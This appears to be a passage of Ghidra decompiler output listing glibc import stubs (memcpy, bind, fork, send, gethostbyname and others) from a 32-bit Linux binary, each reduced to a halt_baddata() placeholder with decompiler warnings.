void * memcpy(void *__dest,void *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memcpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strtoul @ 0806d0c4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtoul@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strlen @ 0806d0c8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t strlen(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strlen@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fopen @ 0806d0cc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fopen@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION unlink @ 0806d0d0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* unlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcpy @ 0806d0d4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION printf @ 0806d0d8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* printf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION chdir @ 0806d0dc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int chdir(char *__path)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* chdir@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION bind @ 0806d0e0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* bind@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atol @ 0806d0e4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atoi @ 0806d0e8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atoi@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcasecmp @ 0806d0ec */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcasecmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION srandom @ 0806d0f0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srandom(uint __seed)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* srandom@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION close @ 0806d0f4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* close@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fwrite @ 0806d0f8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fwrite@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fprintf @ 0806d0fc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION time @ 0806d100 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* time@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION malloc @ 0806d104 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* malloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostname @ 0806d108 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION poll @ 0806d10c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* poll@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION readlink @ 0806d110 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* readlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcat @ 0806d114 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION send @ 0806d118 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* send@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvmsg @ 0806d11c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fork @ 0806d120 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t fork(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fork@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setsockopt @ 0806d124 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION bzero @ 0806d128 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void bzero(void *__s,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* bzero@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sscanf @ 0806d12c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sscanf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __fxstat @ 0806d130 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __fxstat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION htonl @ 0806d134 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htonl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncmp @ 0806d138 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION vfprintf @ 0806d13c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* vfprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION munmap @ 0806d140 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* munmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getsockopt @ 0806d144 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION snprintf @ 0806d148 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* snprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strdup @ 0806d14c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strdup@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostbyname @ 0806d150 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostbyname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvfrom @ 0806d154 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvfrom@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcmp @ 0806d158 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setenv @ 0806d15c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION exit @ 0806d160 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* exit@@GLIBC_2.0 */
  halt_baddata();
}


